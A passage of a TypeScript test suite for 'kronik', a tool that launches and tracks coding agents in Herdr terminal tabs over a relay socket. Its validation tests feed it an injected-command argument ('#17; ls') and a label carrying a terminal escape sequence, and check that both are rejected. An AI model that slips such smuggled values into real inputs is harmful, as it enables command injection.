    const typed = argvs.find((a) => a[0] === 'pane' && a[1] === 'run')!;
    assert.ok(!create.includes('--env'), "the tab's shell outlives the agent, so it isn't told its account");
    assert.match(typed[3], /CONVERSE_ACCOUNT=test-tab-2/);
    assert.deepEqual(
        readRecords<{ account: string }>('agents')
            .map(([id, r]) => [id, r?.account])
            .sort(),
        [
            ['w1:p1', 'test-tab-1'],
            ['w1:p2', 'test-tab-2'],
        ],
    );
    assert.match(typed[3], /KRONIK_SOCKET=/);
    assert.ok(typed[3].includes(`in the breakout room ${breakout},`), 'the agent is told the name of the room that was opened');

    // One that exits as it starts leaves its account free.
    const fake = readFileSync(join(bin, 'herdr'), 'utf8');
    writeFileSync(join(bin, 'herdr'), fake.replace('[{"pid":1},{"pid":2}]', '[{"pid":1}]'));
    await assert.rejects(handoff({ ref: 'PR 2' }, () => fromAgent('test-tab-1')));
    const exited = () => readRecords<{ exited?: boolean }>('agents').find(([id]) => id === 'w1:p2')![1]!.exited;
    assert.equal(exited(), true);

    // So does one that can't be launched, and the error is the launch's own.
    writeFileSync(join(bin, 'herdr'), fake.replace('"pane run":{},', ''));
    await assert.rejects(
        handoff({ ref: 'PR 2' }, () => fromAgent('test-tab-1')),
        /herdr pane exited 1/,
    );
    assert.equal(exited(), true);

    // And one refused before its launch in a tab that is reused.
    const { noteStarted, markVacated } = await import('../dist/agents.js');
    noteStarted('w1:p2');
    markVacated('w1:p2', 'old');
    const reusable = { ...herdr };
    reusable['tab list'] = { tabs: [...herdr['tab list'].tabs, { tab_id: 'w1:t2', label: 'old', workspace_id: 'w1' }] };
    reusable['pane list'] = { panes: [...herdr['pane list'].panes, { pane_id: 'w1:p2', tab_id: 'w1:t2', workspace_id: 'w1' }] };
    // This process's own pid, so that its jobs can be seen.
    reusable['pane process-info'] = { process_info: { shell_pid: process.pid, foreground_processes: [{ pid: process.pid }] } };
    writeFileSync(
        join(bin, 'herdr'),
        `#!/usr/bin/env node\nconst r = ${JSON.stringify(reusable)}[process.argv.slice(2, 4).join(' ')];\n` +
            `if (!r) process.exit(1);\nconsole.log(JSON.stringify({ result: r }));\n`,
    );
    assert.match((await handoff({ ref: 'PR 2', dryRun: true }, () => fromAgent('test-tab-1'))).output, /use tab "old"/);
    await assert.rejects(
        handoff({ ref: 'PR 2', run: 'no-such-skill' }, () => fromAgent('test-tab-1')),
        /no skill named/,
    );
    assert.equal(exited(), true);

    // But not one whose tab another agent took: the account is that one's.
    await assert.rejects(
        handoff({ ref: 'PR 2' }, () => fromAgent('test-tab-1')),
        /was taken while this handoff started/,
    );
    assert.equal(exited(), undefined);
});

test('an agent has started once Herdr sees it, not while its launcher is still busy', async () => {
    const bin = join(root, 'herdr-starting');
    const polls = join(root, 'polls');
    // Busy for two polls, then what `end` says: an agent, or back at the prompt.
    const herdrThat = (end: string) => {
        writeFileSync(polls, '');
        writeFileSync(
            bin,
            `#!/usr/bin/env node\nconst fs = require('fs');\nconst info = process.argv[3] === 'process-info';\n` +
                `if (info) fs.appendFileSync(${JSON.stringify(polls)}, 'x');\n` +
                `const done = fs.readFileSync(${JSON.stringify(polls)}, 'utf8').length > 2;\n` +
                `const idle = done && '${end}' === 'idle', agent = '${end}' === 'other' ? 'codex' : done && '${end}' === 'agent' ? 'claude' : null;\n` +
                `console.log(JSON.stringify({ result: info ? { process_info: { shell_pid: 1, foreground_processes: [{ pid: idle ? 1 : 2 }] } } : { pane: { pane_id: 'w1:p1', tab_id: 'w1:t1', workspace_id: 'w1', agent } } }));\n`,
        );
        chmodSync(bin, 0o755);
    };
    const saved = process.env.HERDR_BIN_PATH;
    process.env.HERDR_BIN_PATH = bin;
    try {
        const quick = { min: 1, every: 1 };
        herdrThat('idle');
        assert.equal(await agentStarted('p', quick), false);
        herdrThat('agent');
        assert.equal(await agentStarted('p', { ...quick, harness: 'claude' }), true);
        assert.equal(readFileSync(polls, 'utf8').length, 3);
        herdrThat('other');
        assert.equal(await agentStarted('p', { ...quick, max: 1, harness: 'claude' }), null);
        // One Herdr doesn't know counts in the end.
        herdrThat('never');
        assert.equal(await agentStarted('p', { ...quick, max: 1, harness: 'claude' }), null);
        assert.equal(await agentStarted('p', { ...quick, max: 1 }), true);
    } finally {
        process.env.HERDR_BIN_PATH = saved;
    }
});

test('every process puts the sockets in one place, whatever its environment', () => {
    const saved = { ...process.env };
    try {
        delete process.env.KRONIK_RUNTIME_DIR;
        process.env.XDG_RUNTIME_DIR = '/elsewhere';
        const run = `/run/user/${process.getuid?.()}`;
        const want = existsSync(run) ? join(run, 'kronik') : join(process.env.KRONIK_STATE_DIR!, 'run');
        assert.equal(socketPath('a-tab-1'), join(want, 'a-tab-1', 'sock'));
    } finally {
        process.env.KRONIK_RUNTIME_DIR = saved.KRONIK_RUNTIME_DIR;
        if (saved.XDG_RUNTIME_DIR === undefined) delete process.env.XDG_RUNTIME_DIR;
        else process.env.XDG_RUNTIME_DIR = saved.XDG_RUNTIME_DIR;
    }
});

test('kronik handoff with KRONIK_SOCKET goes through the relay and exits as it says', async () => {
    const path = join(root, 'cli', 'sock');
    const answers: Answer[] = [
        { ok: true, result: { output: 'Started claude in tab "3."' } },
        { ok: false, error: { exit: 3, message: 'every tab number is in use' } },
    ];
    const got: any[] = [];
    const server = await listen(path, async (line) => (got.push(JSON.parse(line)), answers.shift()!));
    // The server answers in this process, so the CLI runs as a child we
    // wait on without blocking.
    const run = (args: string[], env: NodeJS.ProcessEnv) =>
        new Promise<{ stdout: string; stderr: string; status: number | null }>((resolve) => {
            const out = { stdout: '', stderr: '' };
            const child = spawn(process.execPath, [kronik, ...args], {
                env: { ...process.env, ...env },
                stdio: ['ignore', 'pipe', 'pipe'],
            });
            child.stdout.on('data', (d) => (out.stdout += d));
            child.stderr.on('data', (d) => (out.stderr += d));
            child.on('exit', (status) => resolve({ ...out, status }));
        });
    try {
        let r = await run(['handoff', '--model', 'opus', '--split', 'down', '--run', '/review', 'PR 2'], { KRONIK_SOCKET: path });
        assert.equal(r.status, 0, r.stderr);
        assert.match(r.stdout, /Started claude in tab "3\."/);
        assert.deepEqual(got[0], { method: 'handoff', params: { ref: 'PR 2', run: 'review', model: 'opus', split: 'down', worktree: true } });

        r = await run(['handoff', 'PROJ-1'], { KRONIK_SOCKET: path });
        assert.equal(r.status, 3);
        assert.match(r.stderr, /every tab number is in use/);

        r = await run(['handoff', 'PR2'], { KRONIK_SOCKET: path });
        assert.equal(r.status, 2, 'bad usage is caught before asking the relay');
        assert.equal(got.length, 2);

        answers.push({ ok: true, result: { output: 'Started claude' } });
        r = await run(['handoff', 'owner/repo#17'], { KRONIK_SOCKET: path });
        assert.equal(r.status, 0, r.stderr);
        assert.equal(got[2].params.ref, 'owner/repo#17');
        for (const args of [['#17; ls'], ['--run', '/review', '#17']]) {
            r = await run(['handoff', ...args], { KRONIK_SOCKET: path });
            assert.equal(r.status, 2, args.join(' '));
        }
        assert.equal(got.length, 3);

        const resume = '0b1c2d3e-4f50-4617-8899-aabbccddeeff';
        answers.push({ ok: true, result: { output: 'Started claude' } });
        r = await run(['handoff', '--resume', resume, '--repo', root], { KRONIK_SOCKET: path });
        assert.equal(r.status, 0, r.stderr);
        assert.deepEqual([got[3].params.resume, got[3].params.repo], [resume, root]);
        for (const args of [
            ['nope'],
            [resume, 'PR 2'],
            [resume, '--note', 'x'],
            [resume, '--run', 'x'],
            [resume, '--breakout'],
            [resume, '--harness', 'codex'],
        ]) {
            r = await run(['handoff', '--resume', ...args], { KRONIK_SOCKET: path });
            assert.equal(r.status, 2, args.join(' '));
            assert.doesNotMatch(r.stderr, /relay/);
        }
        assert.equal(got.length, 4);

        // A relay that takes the request and hangs up: no fallback, since
        // it may be handing off already.
        const hangUp = join(root, 'hangup', 'sock');
        const quiet = await listen(hangUp, () => new Promise(() => {}));
        quiet.on('connection', (c) => setTimeout(() => c.destroy(), 200));
        r = await run(['handoff', 'PROJ-1'], { KRONIK_SOCKET: hangUp });
        unlisten(quiet, hangUp);
        assert.equal(r.status, 1);
        assert.match(r.stderr, /may still start/);
        assert.doesNotMatch(r.stderr, /handing off here/);

        r = await run(['handoff', 'PROJ-1'], { KRONIK_SOCKET: join(root, 'nowhere', 'sock') });
        assert.equal(r.status, 1);
        assert.match(r.stderr, /Kronik's relay can't be reached.*and handing off here failed/);
    } finally {
        unlisten(server, path);
    }
});

test('the relay renames and reads only the asker tab', async () => {
    const renamed: string[] = [];
    const herdrCalls = join(root, 'tab-herdr-calls');
    const bin = join(root, 'tab-bin');
    mkdirSync(bin, { recursive: true });
    writeFileSync(
        join(bin, 'herdr'),
        `#!/usr/bin/env node\nrequire('fs').appendFileSync(${JSON.stringify(herdrCalls)}, JSON.stringify(process.argv.slice(2)) + '\\n');\n` +
            `const a = process.argv.slice(2);\n` +
            `if (a[0] === 'tab' && a[1] === 'rename') console.log(JSON.stringify({ result: { tab: { tab_id: a[2], label: a[3] } } }));\n` +
            `else if (a[0] === 'tab' && a[1] === 'list') console.log(JSON.stringify({ result: { tabs: [` +
            `{ tab_id: 'w1:t1', workspace_id: 'w1', label: 'Mine' }, { tab_id: 'w2:t1', workspace_id: 'w2', label: 'Not here' }] } }));\n` +
            `else if (a[0] === 'pane' && a[1] === 'list') console.log(JSON.stringify({ result: { panes: [{ pane_id: 'w1:p1', tab_id: 'w1:t1', workspace_id: 'w1' }] } }));\n` +
            `else process.exit(1);\n`,
    );
    chmodSync(join(bin, 'herdr'), 0o755);
    const saved = process.env.HERDR_BIN_PATH;
    process.env.HERDR_BIN_PATH = join(bin, 'herdr');
    const agent = {
        account: 'k-tab-1',
        nick: 'bender',
        tab: { tab_id: 'w1:t1', workspace_id: 'w1', label: 'Mine' },
        pane: { pane_id: 'w1:p1' },
        workspace: { workspace_id: 'w1' },
        ws: { label: 'K', room: 'k@c.org' },
    } as NonNullable<ReturnType<typeof paneForAccount>>;
    const agentFor = (account: string) => (renamed.push(account), account === 'k-tab-1' ? agent : null);
    const tabRequest: typeof answerTabRequest = (account, method, params) => answerTabRequest(account, method, params, agentFor);
    const ask = (account: string, line: string) => answerRequest(account, line, { tabRequest });
    try {
        const r = await ask('k-tab-1', '{"method":"rename","params":{"label":"PR 7"}}');
        assert.deepEqual(r, { ok: true, result: { label: 'bender: PR 7' } });
        const calls = readFileSync(herdrCalls, 'utf8')
            .trim()
            .split('\n')
            .map((l) => JSON.parse(l));
        assert.deepEqual(
            calls.find((c) => c[1] === 'rename'),
            ['tab', 'rename', 'w1:t1', 'bender: PR 7'],
            'the asker tab, with its name',
        );

        assert.deepEqual(resultOf(await ask('k-tab-1', '{"method":"tab"}')), {
            tab: 'w1:t1',
            label: 'Mine',
            account: 'k-tab-1',
            nick: 'bender',
            workspace: 'K',
        });
        assert.deepEqual(resultOf(await ask('k-tab-1', '{"method":"tabs"}')), { tabs: ['Mine'] }, 'only its own workspace');

        const long = await ask('k-tab-1', '{"method":"rename","params":{"label":"far too long for the tab bar"}}');
        assert.match(errorOf(long).message, /keep it to 20/);
        assert.match(errorOf(await ask('k-tab-9', '{"method":"tab"}')).message, /no pane has the account k-tab-9/);
        assert.match(errorOf(await ask('k-tab-1', '{"method":"rename","params":{"label":"PR 7\\u001b[2J"}}')).message, /control characters/);

        assert.equal(resultOf(await ask('k-tab-1', '{"method":"rename","params":{"label":"4 x"}}')).label, 'bender: 4 x');
        assert.equal(resultOf(await ask('k-tab-1', '{"method":"rename","params":{"label":"4. x"}}')).label, 'bender: x');
        assert.throws(() => answerTabRequest('k-tab-1', 'handoff' as 'tab', {}, agentFor), /not a tab request/);
        assert.equal(errorOf(await ask('k-tab-1', '{"method":"rename","params":{"tab":"w2:t1"}}')).exit, 2, 'no naming another tab');
    } finally {
        process.env.HERDR_BIN_PATH = saved;
    }
});

test('with KRONIK_SOCKET, the agent commands need no Herdr and post as the environment says', async () => {
    const path = join(root, 'agent', 'sock');
    const got: any[] = [];
    const answers: Record<string, (params: { label?: string }) => Answer> = {
        rename: (p) => ({ ok: true, result: { label: `4. ${p.label}` } }),
        tab: () => ({ ok: true, result: { tab: 'w1:t4', label: '4. Old', account: 'k-tab-4', nick: 'tab-4', workspace: 'K' } }),
        tabs: () => ({ ok: true, result: { tabs: ['1. A', '4. Old'] } }),
        presence: () => ({ ok: true, result: {} }),
    };
    const server = await listen(path, async (line) => {
        const req = JSON.parse(line);
        got.push(req);
        return answers[req.method](req.params ?? {});
    });
    const bin = join(root, 'agent-bin');
    mkdirSync(bin, { recursive: true });
    const sent = join(root, 'agent-converse-calls');
    writeFileSync(
        join(bin, 'converse'),
        `#!/usr/bin/env node\nrequire('fs').appendFileSync(${JSON.stringify(sent)}, JSON.stringify(process.argv.slice(2)) + '\\n');\nconsole.log('Sent');\n`,
    );
    chmodSync(join(bin, 'converse'), 0o755);
    const env = {
        KRONIK_SOCKET: path,
        CONVERSE_ACCOUNT: 'k-tab-4',
        CONVERSE_ROOM: 'k@muc.example.org',
        CONVERSE_SOCKET: join(root, 'daemon.sock'),
        KRONIK_CONVERSE_BIN: join(bin, 'converse'),
        // No Herdr in the sandbox: any call to it fails.
        HERDR_ENV: '',
        HERDR_BIN_PATH: '/nonexistent/herdr',
    };
    const run = (args: string[]) =>
        new Promise<{ stdout: string; stderr: string; status: number | null }>((resolve) => {
            const out = { stdout: '', stderr: '' };
            const child = spawn(process.execPath, [kronik, ...args], { env: { ...process.env, ...env }, stdio: ['ignore', 'pipe', 'pipe'] });
            child.stdout.on('data', (d) => (out.stdout += d));
            child.stderr.on('data', (d) => (out.stderr += d));
            child.on('exit', (status) => resolve({ ...out, status }));
        });
    try {
        let r = await run(['rename', 'PR 7']);
        assert.equal(r.status, 0, r.stderr);
        assert.equal(r.stdout, 'Renamed tab to "4. PR 7"\n');
        assert.deepEqual(got.at(-1), { method: 'rename', params: { label: 'PR 7' } });

        assert.equal((await run(['tab'])).stdout, '4. Old\n');
        assert.equal((await run(['tabs'])).stdout, '1. A\n4. Old\n');
        assert.equal((await run(['account'])).stdout, 'k-tab-4\n');
        assert.equal((await run(['check'])).status, 0);

        r = await run(['rename', 'far too long for the tab bar']);
        assert.equal(r.status, 1);
        assert.equal(got.at(-1).method, 'tab', 'a bad label never reaches the relay');

        r = await run(['status', 'Implementing PR 7', 'PR 7']);
        assert.equal(r.status, 0, r.stderr);
        assert.match(r.stdout, /Renamed tab to "4\. PR 7"/);
        const calls = readFileSync(sent, 'utf8')
            .trim()
            .split('\n')
            .map((l) => JSON.parse(l));
        assert.deepEqual(calls[0], ['send', 'k@muc.example.org', 'Implementing PR 7']);
        assert.deepEqual(calls[1], ['presence', 'set', 'dnd', 'Implementing PR 7']);
        assert.deepEqual(got.at(-1), { method: 'presence', params: { show: 'dnd', text: 'Implementing PR 7' } });

        answers.rename = () => ({ ok: false, error: { exit: 1, message: 'no agent is running as k-tab-4' } });
        r = await run(['status', 'Implementing PR 7', 'PR 7']);
        assert.equal(r.status, 1);
        assert.match(r.stderr, /no agent is running/);
        assert.equal(readFileSync(sent, 'utf8').trim().split('\n').length, 2, 'nothing posted when the rename was refused');

        answers.tab = () => ({ ok: false, error: { exit: 1, message: 'no pane has the account k-tab-4' } });
        assert.match((await run(['account'])).stderr, /no pane has the account/, 'the relay says why');

        // No relay and no Herdr: the error says both.
        env.KRONIK_SOCKET = join(root, 'nowhere', 'sock');
        r = await run(['rename', 'PR 7']);
        assert.equal(r.status, 1);
        assert.match(r.stderr, /relay can't be reached.*and doing it here failed: not in a Herdr pane/);
        assert.equal((await run(['check'])).status, 1);
    } finally {
        unlisten(server, path);
    }
});
